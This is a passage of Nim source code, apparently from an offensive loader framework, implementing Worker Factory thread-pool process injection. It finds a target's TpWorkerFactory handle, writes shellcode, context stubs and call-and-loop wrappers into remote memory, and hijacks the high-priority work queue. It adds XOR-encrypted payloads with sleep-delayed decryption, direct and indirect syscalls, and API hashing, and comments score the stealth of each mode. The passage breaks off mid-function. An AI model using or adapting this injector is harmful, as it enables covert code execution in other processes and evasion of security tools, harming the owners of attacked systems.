                       ((totalHandles.int + 15) * sizeof(PROCESS_HANDLE_TABLE_ENTRY_INFO))

      pProcessSnapshotInfo = cast[PPROCESS_HANDLE_SNAPSHOT_INFORMATION](
        HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, handleInfoSize)
      )
      if pProcessSnapshotInfo == nil:
        when defined(VERBOSE):
          echo "[!] HeapAlloc failed for process snapshot"
        return 0

      # Query process handle information (ProcessHandleInformation = 51)
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtQueryInformationProcess(
          hProcess,
          cast[PROCESSINFOCLASS](51),
          cast[PVOID](pProcessSnapshotInfo),
          handleInfoSize.ULONG,
          nil
        )
      else:
        # WinAPI fallback
        let pNtQueryInformationProcess = cast[proc(
          ProcessHandle: HANDLE,
          ProcessInformationClass: PROCESSINFOCLASS,
          ProcessInformation: PVOID,
          ProcessInformationLength: ULONG,
          ReturnLength: PULONG
        ): NTSTATUS {.stdcall.}](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationProcess"))

        status = pNtQueryInformationProcess(
          hProcess,
          cast[PROCESSINFOCLASS](51),
          cast[PVOID](pProcessSnapshotInfo),
          handleInfoSize.ULONG,
          nil
        )

      if status != 0:
        when defined(VERBOSE):
          echo &"[!] NtQueryInformationProcess failed: 0x{status:08X}"
        HeapFree(GetProcessHeap(), 0, pProcessSnapshotInfo)
        return 0

      # Iterate through all handles
      var pProcSnapHandles = cast[ptr UncheckedArray[PROCESS_HANDLE_TABLE_ENTRY_INFO]](addr pProcessSnapshotInfo.Handles)

      for i in 0 ..< pProcessSnapshotInfo.NumberOfHandles:
        # Duplicate handle to our process
        if DuplicateHandle(
          hProcess,
          pProcSnapHandles[i].HandleValue,
          GetCurrentProcess(),
          addr duplicatedHandle,
          WORKER_FACTORY_ALL_ACCESS,
          FALSE,
          0
        ) == 0:
          continue

        # Query object type
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          status = NtQueryObject(
            duplicatedHandle,
            ObjectTypeInformation,
            nil,
            0,
            addr objectTypeReturnLen
          )
        else:
          block:
            let pNtQueryObject = cast[proc(
              Handle: HANDLE,
              ObjectInformationClass: OBJECT_INFORMATION_CLASS,
              ObjectInformation: PVOID,
              ObjectInformationLength: ULONG,
              ReturnLength: PULONG
            ): NTSTATUS {.stdcall.}](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryObject"))

            status = pNtQueryObject(
              duplicatedHandle,
              ObjectTypeInformation,
              nil,
              0,
              addr objectTypeReturnLen
            )

        if status != STATUS_INFO_LENGTH_MISMATCH:
          CloseHandle(duplicatedHandle)
          continue

        # Allocate buffer for object type info
        objectInfo = cast[PPUBLIC_OBJECT_TYPE_INFORMATION](
          HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, objectTypeReturnLen)
        )
        if objectInfo == nil:
          CloseHandle(duplicatedHandle)
          continue

        # Query object type again with buffer
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          status = NtQueryObject(
            duplicatedHandle,
            ObjectTypeInformation,
            cast[PVOID](objectInfo),
            objectTypeReturnLen,
            nil
          )
        else:
          block:
            let pNtQueryObject = cast[proc(
              Handle: HANDLE,
              ObjectInformationClass: OBJECT_INFORMATION_CLASS,
              ObjectInformation: PVOID,
              ObjectInformationLength: ULONG,
              ReturnLength: PULONG
            ): NTSTATUS {.stdcall.}](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryObject"))

            status = pNtQueryObject(
              duplicatedHandle,
              ObjectTypeInformation,
              cast[PVOID](objectInfo),
              objectTypeReturnLen,
              nil
            )

        if status == 0:
          # Check if this is TpWorkerFactory
          let targetPtr = unsafeAddr(targetTypeName[0])
          let bufferPtr = cast[pointer](objectInfo.TypeName.Buffer)
          if wcsncmp(targetPtr, bufferPtr, wcslen(targetPtr)) == 0:
            when defined(VERBOSE):
              echo &"[+] Found WorkerFactory handle: 0x{cast[uint64](duplicatedHandle):X}"
            HeapFree(GetProcessHeap(), 0, objectInfo)
            HeapFree(GetProcessHeap(), 0, pProcessSnapshotInfo)
            return duplicatedHandle

        HeapFree(GetProcessHeap(), 0, objectInfo)
        CloseHandle(duplicatedHandle)

      # Not found
      HeapFree(GetProcessHeap(), 0, pProcessSnapshotInfo)
      when defined(VERBOSE):
        echo "[!] WorkerFactory handle not found"
      return 0

    #═══════════════════════════════════════════════════════════════
    # Worker Factory Injection Implementation
    #═══════════════════════════════════════════════════════════════

    proc workerFactoryInject*(hProcess: HANDLE, hWorkerFactory: HANDLE, shellcode: seq[byte], rwxAddr: PVOID): bool =
      ## Core Worker Factory injection using TP_WORK queue method
      ## Does NOT overwrite StartRoutine - uses thread pool work queues for stability
      ## Assumes shellcode is already written to rwxAddr

      when defined(VERBOSE):
        echo "[*] Injecting via TP_WORK queue method..."

      var
        workerFactoryInfo: WORKER_FACTORY_BASIC_INFORMATION
        status: NTSTATUS
        pFullTpPoolBuffer: PFULL_TP_POOL
        pFullTpWork: PFULL_TP_WORK
        pRemoteFullTpWork: PFULL_TP_WORK
        pRemoteWorkItemTaskNode: PLIST_ENTRY
        taskQueueHighPriorityList: PLIST_ENTRY
        bytesRead: SIZE_T = 0
        bytesWritten: SIZE_T = 0

      # Initialize WinAPI functions if not using syscalls
      when not (USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS):
        if pNtQueryInformationWorkerFactory == nil:
          initWorkerFactoryWinAPI()
          if pNtQueryInformationWorkerFactory == nil:
            when defined(VERBOSE):
              echo "[!] Failed to initialize Worker Factory WinAPI functions"
            return false

      # Query WorkerFactory to get StartParameter (TP_POOL address)
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtQueryInformationWorkerFactory(
          hWorkerFactory,
          workerFactoryBasicInformation,
          addr workerFactoryInfo,
          cast[ULONG](sizeof(WORKER_FACTORY_BASIC_INFORMATION)),
          nil
        )
      else:
        status = pNtQueryInformationWorkerFactory(
          hWorkerFactory,
          workerFactoryBasicInformation,
          addr workerFactoryInfo,
          cast[ULONG](sizeof(WORKER_FACTORY_BASIC_INFORMATION)),
          nil
        )

      if status != 0:
        when defined(VERBOSE):
          echo &"[!] NtQueryInformationWorkerFactory failed: 0x{status:08X}"
        return false

      when defined(VERBOSE):
        echo &"[*] StartParameter (TP_POOL): 0x{cast[uint64](workerFactoryInfo.StartParameter):016X}"
        echo &"[*] Shellcode address: 0x{cast[uint64](rwxAddr):016X}"

      # Prepare callback address - wrap with context init if not using CoE (unless Caro-Inline)
      var callbackAddr: PVOID = rwxAddr  # Default to raw shellcode

      # Special case: Caro-Inline always uses context stub (thread pool requirement)
      when USE_CARO_INLINE:
        when defined(VERBOSE):
          echo "[*] Wrapping Caro-Inline stub with context initialization (required for Worker Factory)"

        # Build context init stub (Caro-Inline stub is at rwxAddr in remote process)
        let contextStub = buildContextInitStub(rwxAddr)

        # Allocate memory for context stub in remote process
        let stubAddr = VirtualAllocEx(hProcess, NULL, cast[SIZE_T](contextStub.len), MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READ)
        if stubAddr == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx [ContextStub] failed: {GetLastError()}"
          return false

        # Write context stub to remote process
        if WriteProcessMemory(hProcess, stubAddr, unsafeAddr contextStub[0], cast[SIZE_T](contextStub.len), NULL) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory [ContextStub] failed: {GetLastError()}"
          return false

        when defined(VERBOSE):
          echo &"[+] Context stub allocated at 0x{cast[uint64](stubAddr):016X}"

        # Use context stub as callback (it will call Caro-Inline stub)
        callbackAddr = stubAddr
      else:
        # For non-Caro-Inline: only use context stub if CoE is disabled
        when not USE_COE_WRAPPER:
          when defined(VERBOSE):
            echo "[*] Wrapping shellcode with context initialization stub"

          # Build context init stub (beacon is at rwxAddr in remote process)
          let contextStub = buildContextInitStub(rwxAddr)

          # Allocate memory for context stub in remote process
          let stubAddr = VirtualAllocEx(hProcess, NULL, cast[SIZE_T](contextStub.len), MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READ)
          if stubAddr == nil:
            when defined(VERBOSE):
              echo &"[!] VirtualAllocEx [ContextStub] failed: {GetLastError()}"
            return false

          # Write context stub to remote process
          if WriteProcessMemory(hProcess, stubAddr, unsafeAddr contextStub[0], cast[SIZE_T](contextStub.len), NULL) == 0:
            when defined(VERBOSE):
              echo &"[!] WriteProcessMemory [ContextStub] failed: {GetLastError()}"
            return false

          when defined(VERBOSE):
            echo &"[+] Context stub allocated at 0x{cast[uint64](stubAddr):016X}"

          # Use context stub as callback (it will call the beacon)
          callbackAddr = stubAddr
        else:
          when defined(VERBOSE):
            echo "[*] CoE wrapper enabled - using direct callback (no context stub)"

      # Create FULL_TP_WORK callback structure locally
      pFullTpWork = cast[PFULL_TP_WORK](CreateThreadpoolWork(
        cast[PTP_WORK_CALLBACK](callbackAddr),
        nil,
        nil
      ))

      if pFullTpWork == nil:
        when defined(VERBOSE):
          echo &"[!] CreateThreadpoolWork failed: {GetLastError()}"
        return false

      when defined(VERBOSE):
        echo "[+] Created local TP_WORK structure"

      # Allocate heap buffer for TP_POOL structure
      pFullTpPoolBuffer = cast[PFULL_TP_POOL](HeapAlloc(
        GetProcessHeap(),
        HEAP_ZERO_MEMORY,
        sizeof(FULL_TP_POOL)
      ))

      if pFullTpPoolBuffer == nil:
        when defined(VERBOSE):
          echo &"[!] HeapAlloc failed: {GetLastError()}"
        return false

      # Read TP_POOL structure from target process
      if ReadProcessMemory(hProcess, workerFactoryInfo.StartParameter, pFullTpPoolBuffer, sizeof(FULL_TP_POOL), addr bytesRead) == 0:
        when defined(VERBOSE):
          echo &"[!] ReadProcessMemory (TP_POOL) failed: {GetLastError()}"
        HeapFree(GetProcessHeap(), 0, pFullTpPoolBuffer)
        return false

      when defined(VERBOSE):
        echo &"[+] Read {bytesRead} bytes of TP_POOL structure"

      # Associate callback with target process' TP_POOL
      taskQueueHighPriorityList = addr(pFullTpPoolBuffer.TaskQueue[TP_CALLBACK_PRIORITY_HIGH].Queue)

      pFullTpWork.CleanupGroupMember.Pool = cast[PFULL_TP_POOL](workerFactoryInfo.StartParameter)
      pFullTpWork.Task.ListEntry.Flink = taskQueueHighPriorityList
      pFullTpWork.Task.ListEntry.Blink = taskQueueHighPriorityList
      pFullTpWork.WorkState.Union_1.Exchange = 2

      when defined(VERBOSE):
        echo "[+] Configured TP_WORK structure"

      # Allocate memory in target process for FULL_TP_WORK structure
      pRemoteFullTpWork = cast[PFULL_TP_WORK](VirtualAllocEx(
        hProcess,
        nil,
        sizeof(FULL_TP_WORK),
        MEM_COMMIT or MEM_RESERVE,
        PAGE_READWRITE
      ))

      if pRemoteFullTpWork == nil:
        when defined(VERBOSE):
          echo &"[!] VirtualAllocEx (TP_WORK) failed: {GetLastError()}"
        HeapFree(GetProcessHeap(), 0, pFullTpPoolBuffer)
        return false

      when defined(VERBOSE):
        echo &"[+] Allocated TP_WORK in target at 0x{cast[uint64](pRemoteFullTpWork):016X}"

      # Write FULL_TP_WORK structure to target process
      if WriteProcessMemory(hProcess, pRemoteFullTpWork, pFullTpWork, sizeof(FULL_TP_WORK), addr bytesWritten) == 0:
        when defined(VERBOSE):
          echo &"[!] WriteProcessMemory (TP_WORK) failed: {GetLastError()}"
        HeapFree(GetProcessHeap(), 0, pFullTpPoolBuffer)
        return false

      when defined(VERBOSE):
        echo &"[+] Written {bytesWritten} bytes of TP_WORK structure"

      # Manipulate task queue linked list to insert our malicious work item
      pRemoteWorkItemTaskNode = addr(pRemoteFullTpWork.Task.ListEntry)

      # Update Flink pointer
      if WriteProcessMemory(
        hProcess,
        addr(pFullTpPoolBuffer.TaskQueue[TP_CALLBACK_PRIORITY_HIGH].Queue.Flink),
        addr pRemoteWorkItemTaskNode,
        sizeof(pRemoteWorkItemTaskNode),
        nil
      ) == 0:
        when defined(VERBOSE):
          echo &"[!] WriteProcessMemory (Flink) failed: {GetLastError()}"
        HeapFree(GetProcessHeap(), 0, pFullTpPoolBuffer)
        return false

      # Update Blink pointer
      if WriteProcessMemory(
        hProcess,
        addr(pFullTpPoolBuffer.TaskQueue[TP_CALLBACK_PRIORITY_HIGH].Queue.Blink),
        addr pRemoteWorkItemTaskNode,
        sizeof(pRemoteWorkItemTaskNode),
        nil
      ) == 0:
        when defined(VERBOSE):
          echo &"[!] WriteProcessMemory (Blink) failed: {GetLastError()}"
        HeapFree(GetProcessHeap(), 0, pFullTpPoolBuffer)
        return false

      when defined(VERBOSE):
        echo "[+] TP_WORK queue manipulation successful!"
        echo "[*] Work item inserted into high-priority task queue"

      # Cleanup local resources
      # Note: Don't close pFullTpWork - it's now owned by the target process's thread pool
      HeapFree(GetProcessHeap(), 0, pFullTpPoolBuffer)

      return true

    #═══════════════════════════════════════════════════════════════
    # Main Worker Factory Technique Entry Points
    #═══════════════════════════════════════════════════════════════

    when USE_CARO_KANN:
      proc workerFactoryCaroKannRemote*(hProcess: HANDLE,
                                        hWorkerFactory: HANDLE,
                                        shellcode: seq[byte],
                                        xorKey: uint32,
                                        sleepMs: uint32): bool =
        ## Worker Factory + Caro-Kann: Encrypted shellcode with delayed decryption
        ## Achieves 9.2/10 stealth (encrypted payload + thread pool work queue)

        when defined(VERBOSE):
          echo "[*] Worker Factory + Caro-Kann mode"
          echo &"[*] XOR key: 0x{xorKey.toHex()}"
          echo &"[*] Sleep time: {sleepMs}ms"
          echo &"[*] Shellcode size: {shellcode.len} bytes"

        # Step 1: XOR encrypt shellcode
        let encryptedShellcode = xorEncryptWorkerFactory(shellcode, xorKey)

        when defined(VERBOSE):
          echo &"[+] Shellcode encrypted ({encryptedShellcode.len} bytes)"

        # Step 2: Build Caro-Kann stub
        var stub = buildWorkerFactoryCaroKannStub(encryptedShellcode, xorKey, sleepMs)

        when defined(VERBOSE):
          echo &"[+] Caro-Kann stub built ({stub.len} bytes)"

        # Step 3: Allocate memory for stub + encrypted shellcode
        let totalSize = cast[SIZE_T](stub.len + encryptedShellcode.len)

        var remoteAddr: PVOID
        when USE_RWX_HUNT:
          # Use existing RWX memory (9.5/10 stealth - no new allocation!)
          when defined(VERBOSE):
            echo "[*] Using RWX Hunter for existing memory"

          # RWX Hunter already allocated, passed via loader
          # This path handled in loader/execution.nim
          return false  # Signal to use RWX path
        else:
          # Standard allocation: RW → RWX
          remoteAddr = VirtualAllocEx(hProcess, nil, totalSize,
                                      MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)

          if remoteAddr == nil:
            when defined(VERBOSE):
              echo "[!] VirtualAllocEx failed"
            return false

          when defined(VERBOSE):
            echo &"[+] Allocated {totalSize} bytes at 0x{cast[uint64](remoteAddr).toHex()}"

        # Step 4: Optionally allocate CoE wrapper if --coe-wrapper flag enabled
        let encryptedShellcodeAddr = cast[PVOID](cast[uint64](remoteAddr) + stub.len.uint64)

        when USE_COE_WRAPPER:
          when defined(VERBOSE):
            echo "[*] CoE wrapper enabled for Worker Factory + Caro-Kann"

          # Build 14-byte CoE wrapper that calls shellcode then loops
          var coeWrapper: array[14, byte] = [
            0x48'u8, 0xB8'u8,                          # mov rax, imm64
            0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <shellcode addr low 32>
            0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <shellcode addr high 32>
            0xFF'u8, 0xD0'u8,                          # call rax
            0xEB'u8, 0xFE'u8                           # jmp $ (infinite loop)
          ]

          # Patch wrapper with shellcode address (encryptedShellcodeAddr = decrypted location)
          let shellcodeAddrValue = cast[uint64](encryptedShellcodeAddr)
          copyMem(addr coeWrapper[2], unsafeAddr shellcodeAddrValue, 8)

          # Allocate memory for CoE wrapper in remote process
          let wrapperSize = cast[SIZE_T](coeWrapper.len)
          var wrapperAddr: PVOID = VirtualAllocEx(hProcess, nil, wrapperSize,
                                                   MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if wrapperAddr == nil:
            when defined(VERBOSE):
              echo "[!] VirtualAllocEx (CoE wrapper) failed"
            return false

          # Write CoE wrapper
          var wrapperBytesWritten: SIZE_T
          if WriteProcessMemory(hProcess, wrapperAddr, unsafeAddr coeWrapper[0],
                               wrapperSize, addr wrapperBytesWritten) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory (CoE wrapper) failed"
            return false

          # Change wrapper to RX
          var wrapperOldProtect: DWORD
          if VirtualProtectEx(hProcess, wrapperAddr, wrapperSize, PAGE_EXECUTE_READ,
                             addr wrapperOldProtect) == 0:
            when defined(VERBOSE):
              echo "[!] VirtualProtectEx (CoE wrapper) failed"
            return false

          when defined(VERBOSE):
            echo &"[+] CoE wrapper allocated at: {cast[uint64](wrapperAddr):#x}"

          # Patch stub: EGG3 jumps to wrapper (not shellcode directly)
          if not patchWorkerFactoryStubEggs(stub, remoteAddr, encryptedShellcodeAddr, wrapperAddr):
            when defined(VERBOSE):
              echo "[!] Failed to patch stub EGGs"
            return false
        else:
          # Original behavior: EGG3 jumps directly to shellcode
          if not patchWorkerFactoryStubEggs(stub, remoteAddr, encryptedShellcodeAddr):
            when defined(VERBOSE):
              echo "[!] Failed to patch stub EGGs"
            return false

        when defined(VERBOSE):
          echo "[+] Stub EGGs patched"

        # Step 5: Combine stub + encrypted shellcode
        var fullPayload = newSeq[byte](totalSize)
        copyMem(addr fullPayload[0], addr stub[0], stub.len)
        copyMem(addr fullPayload[stub.len], unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

        # Step 6: Write combined payload
        var bytesWritten: SIZE_T
        if WriteProcessMemory(hProcess, remoteAddr, addr fullPayload[0],
                             totalSize, addr bytesWritten) == 0:
          when defined(VERBOSE):
            echo "[!] WriteProcessMemory failed"
          return false

        when defined(VERBOSE):
          echo &"[+] Wrote {bytesWritten} bytes to remote process"

        # Step 7: Change protection to RWX (allows in-place decryption)
        var oldProtect: ULONG
        if VirtualProtectEx(hProcess, remoteAddr, totalSize,
                           PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtectEx failed"
          return false

        when defined(VERBOSE):
          echo "[+] Changed memory to RWX"

        # Step 8: Inject via TP_WORK
        # With CoE: use simple JMP wrapper (doesn't expect return)
        # Without CoE: use context init stub (expects return for cleanup)
        var callbackAddr: PVOID

        when USE_COE_WRAPPER:
          # Simple JMP wrapper - doesn't expect return (for CoE infinite loop)
          # Just jumps directly to Caro-Kann stub
          when defined(VERBOSE):
            echo "[*] Using simple JMP callback for CoE (no return expected)"
          callbackAddr = remoteAddr  # Point directly to Caro-Kann stub
        else:
          # Normal: wrap with context initialization stub that expects return
          when defined(VERBOSE):
            echo "[*] Wrapping shellcode with context initialization stub"

          let contextStub = buildContextInitStub(remoteAddr)

          # Allocate memory for context stub
          let contextSize = cast[SIZE_T](contextStub.len)
          var contextAddr: PVOID = VirtualAllocEx(hProcess, nil, contextSize,
                                                   MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if contextAddr == nil:
            when defined(VERBOSE):
              echo "[!] VirtualAllocEx (context stub) failed"
            return false

          # Write context stub
          var contextBytesWritten: SIZE_T
          if WriteProcessMemory(hProcess, contextAddr, unsafeAddr contextStub[0],
                               contextSize, addr contextBytesWritten) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory (context stub) failed"
            return false

          # Change context stub to RX
          var contextOldProtect: DWORD
          if VirtualProtectEx(hProcess, contextAddr, contextSize, PAGE_EXECUTE_READ,
                             addr contextOldProtect) == 0:
            when defined(VERBOSE):
              echo "[!] VirtualProtectEx (context stub) failed"
            return false

          when defined(VERBOSE):
            echo &"[+] Context stub allocated at {cast[uint64](contextAddr):#x}"

          callbackAddr = contextAddr  # Point to context stub which calls Caro-Kann stub

        # Pass callback address to workerFactoryInject
        let success = workerFactoryInject(hProcess, hWorkerFactory, shellcode, callbackAddr)

        when defined(VERBOSE):
          if success:
            echo "[+] Worker Factory + Caro-Kann injection complete"
            echo &"[*] Stub will Sleep({sleepMs}ms), decrypt, execute, loop"
          else:
            echo "[!] Worker Factory injection failed"

        return success

    # Worker Factory + Caro-Kann XOR2: Inline-generated decryptor stub
    when USE_CARO_INLINE:
      proc workerFactoryCaroKannXor2Remote*(hProcess: HANDLE,
                                            hWorkerFactory: HANDLE,
                                            shellcode: seq[byte],
                                            xorKey: uint32,
                                            sleepMs: uint32): bool =
          ## Worker Factory + Caro-XOR2: Inline encrypted stub with thread pool work queue
          ## Two-stage memory layout: RW encrypted shellcode + RX decryptor stub
          when defined(VERBOSE):
            echo "[*] Worker Factory + Caro-Kann XOR2 mode"
            echo &"[*] XOR key: 0x{xorKey.toHex()}"
            echo &"[*] Sleep time: {sleepMs}ms"
            echo &"[*] Shellcode size: {shellcode.len} bytes"

          # Step 1: Encrypt shellcode with XOR32 (DWORD-aligned)
          let encryptedShellcode = xorEncrypt32(shellcode, xorKey)
          when defined(VERBOSE):
            echo &"[+] Shellcode encrypted ({encryptedShellcode.len} bytes)"

          # Step 2: Allocate RW memory in target process for encrypted shellcode
          var payloadAddr: PVOID = nil
          var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status1 = NtAllocateVirtualMemory(
              hProcess,
              addr payloadAddr,
              0,
              addr payloadSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if status1 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory failed: 0x{status1:08X}"
              return false
          else:
            payloadAddr = VirtualAllocEx(hProcess, nil, payloadSize,
                                        MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if payloadAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAllocEx failed"
              return false

          when defined(VERBOSE):
            echo &"[+] Allocated {payloadSize} bytes for encrypted shellcode at 0x{cast[uint64](payloadAddr).toHex()}"

          # Step 3: Write encrypted shellcode to target process
          var bytesWritten: SIZE_T
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status2 = NtWriteVirtualMemory(
              hProcess,
              payloadAddr,
              unsafeAddr encryptedShellcode[0],
              payloadSize,
              addr bytesWritten
            )
            if status2 != 0:
              when defined(VERBOSE):
                echo &"[!] NtWriteVirtualMemory failed: 0x{status2:08X}"
              return false
          else:
            if WriteProcessMemory(hProcess, payloadAddr, unsafeAddr encryptedShellcode[0],
                                 payloadSize, addr bytesWritten) == 0:
              when defined(VERBOSE):
                echo "[!] WriteProcessMemory failed"
              return false

          when defined(VERBOSE):
            echo &"[+] Wrote {bytesWritten} bytes of encrypted shellcode"

          # Step 4: Get function addresses for stub generation (valid in remote process)
          when defined(iatHashing):
            let sleepAddr = cast[pointer](getSleep())
            when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
              # Get real NtProtectVirtualMemory from ntdll (use direct call for ntdll APIs)
              let ntProtectAddr = cast[pointer](GetProcAddress(
                GetModuleHandleA("ntdll.dll"),
                "NtProtectVirtualMemory"
              ))
            else:
              let ntProtectAddr = cast[pointer](getVirtualProtect())
          else:
            let sleepAddr = cast[pointer](GetProcAddress(
              GetModuleHandleA("kernel32.dll"),
              "Sleep"
            ))
            when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
              # Get real NtProtectVirtualMemory from ntdll (not our syscall wrapper!)
              let ntProtectAddr = cast[pointer](GetProcAddress(
                GetModuleHandleA("ntdll.dll"),
                "NtProtectVirtualMemory"
              ))
            else:
              let ntProtectAddr = cast[pointer](GetProcAddress(
                GetModuleHandleA("kernel32.dll"),
                "VirtualProtect"
              ))

          # Step 5: Optionally create CoE wrapper if --coe-wrapper flag enabled
          var stubData: seq[byte]
          when USE_COE_WRAPPER:
            when defined(VERBOSE):
              echo "[*] CoE wrapper enabled for Worker Factory + Caro-Inline"

            # Build 14-byte CoE wrapper that calls shellcode then loops
            var coeWrapper: array[14, byte] = [
              0x48'u8, 0xB8'u8,                          # mov rax, imm64
              0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <shellcode addr low 32>
              0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <shellcode addr high 32>
              0xFF'u8, 0xD0'u8,                          # call rax
              0xEB'u8, 0xFE'u8                           # jmp $ (infinite loop)
            ]

            # Patch wrapper with decrypted shellcode address
            let shellcodeAddrValue = cast[uint64](payloadAddr)
            copyMem(addr coeWrapper[2], unsafeAddr shellcodeAddrValue, 8)

            # Allocate CoE wrapper in remote process
            let wrapperSize = cast[SIZE_T](coeWrapper.len)
            var wrapperAddr: PVOID = nil
            var wrapperAllocSize = wrapperSize

            when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
              let wrapperStatus1 = NtAllocateVirtualMemory(
                hProcess,
                addr wrapperAddr,
                0,
                addr wrapperAllocSize,
                MEM_COMMIT or MEM_RESERVE,
                PAGE_READWRITE
              )
              if wrapperStatus1 != 0:
                when defined(VERBOSE):
                  echo &"[!] NtAllocateVirtualMemory (CoE wrapper) failed: 0x{wrapperStatus1:08X}"
                return false
            else:
              wrapperAddr = VirtualAllocEx(hProcess, nil, wrapperSize,
                                          MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
              if wrapperAddr == nil:
                when defined(VERBOSE):
                  echo "[!] VirtualAllocEx (CoE wrapper) failed"
                return false

            # Write CoE wrapper
            var wrapperBytesWritten: SIZE_T
            when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
              let wrapperStatus2 = NtWriteVirtualMemory(
                hProcess,
                wrapperAddr,
                unsafeAddr coeWrapper[0],
                wrapperSize,
                addr wrapperBytesWritten
              )
              if wrapperStatus2 != 0:
                when defined(VERBOSE):
                  echo &"[!] NtWriteVirtualMemory (CoE wrapper) failed: 0x{wrapperStatus2:08X}"
                return false
            else:
              if WriteProcessMemory(hProcess, wrapperAddr, unsafeAddr coeWrapper[0],
                                   wrapperSize, addr wrapperBytesWritten) == 0:
                when defined(VERBOSE):
                  echo "[!] WriteProcessMemory (CoE wrapper) failed"
                return false

            # Change wrapper to RX
            var wrapperOldProtect: ULONG
            when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
              var wrapperProtectSize = wrapperSize
              let wrapperStatus3 = NtProtectVirtualMemory(
                hProcess,
                addr wrapperAddr,
                addr wrapperProtectSize,
                PAGE_EXECUTE_READ,
                addr wrapperOldProtect
              )
              if wrapperStatus3 != 0:
                when defined(VERBOSE):
                  echo &"[!] NtProtectVirtualMemory (CoE wrapper) failed: 0x{wrapperStatus3:08X}"
                return false
            else:
              if VirtualProtectEx(hProcess, wrapperAddr, wrapperSize, PAGE_EXECUTE_READ,
                                 addr wrapperOldProtect) == 0:
                when defined(VERBOSE):
                  echo "[!] VirtualProtectEx (CoE wrapper) failed"
                return false

            when defined(VERBOSE):
              echo &"[+] CoE wrapper allocated at: {cast[uint64](wrapperAddr):#x}"

            # Generate Caro-Inline stub to jump to wrapper (not shellcode directly)
            stubData = generateCaroKannStub(
              shellcodeAddr = payloadAddr,
              shellcodeSize = encryptedShellcode.len,
              xorKey = xorKey,
              sleepTime = cast[DWORD](sleepMs),
              sleepAddr = sleepAddr,
              ntProtectAddr = ntProtectAddr,
              useCoEWrapper = false,
              jumpAddr = wrapperAddr
            )
          else:
            # Normal: generate Caro stub to jump directly to shellcode
            stubData = generateCaroKannStub(
              shellcodeAddr = payloadAddr,
              shellcodeSize = encryptedShellcode.len,
              xorKey = xorKey,
              sleepTime = cast[DWORD](sleepMs),
              sleepAddr = sleepAddr,
              ntProtectAddr = ntProtectAddr,
              useCoEWrapper = false
            )

          when defined(VERBOSE):
            echo &"[+] Generated inline Caro-Kann stub: {stubData.len} bytes"

          # Step 6: Allocate RX memory in target process for stub
          var stubAddr: PVOID = nil
          var stubSize: SIZE_T = cast[SIZE_T](stubData.len)

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status3 = NtAllocateVirtualMemory(
              hProcess,
              addr stubAddr,
              0,
              addr stubSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_EXECUTE_READ
            )
            if status3 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory (stub) failed: 0x{status3:08X}"
              return false
          else:
            stubAddr = VirtualAllocEx(hProcess, nil, stubSize,
                                     MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READ)
            if stubAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAllocEx (stub) failed"
              return false

          when defined(VERBOSE):
            echo &"[+] Allocated {stubSize} bytes for stub at 0x{cast[uint64](stubAddr).toHex()}"

          # Step 7: Write stub to target process
          # Need to temporarily change to RW for writing
          var oldProtect: ULONG
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            var tempSize = stubSize
            let status4 = NtProtectVirtualMemory(
              hProcess,
              addr stubAddr,
              addr tempSize,
              PAGE_READWRITE,
              addr oldProtect
            )
            if status4 != 0:
              when defined(VERBOSE):
                echo &"[!] NtProtectVirtualMemory (RW) failed: 0x{status4:08X}"
              return false
          else:
            if VirtualProtectEx(hProcess, stubAddr, stubSize,
                               PAGE_READWRITE, addr oldProtect) == 0:
              when defined(VERBOSE):
                echo "[!] VirtualProtectEx failed"
              return false

          # Write stub
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status5 = NtWriteVirtualMemory(
              hProcess,
              stubAddr,
              unsafeAddr stubData[0],
              stubSize,
              addr bytesWritten
            )
            if status5 != 0:
              when defined(VERBOSE):
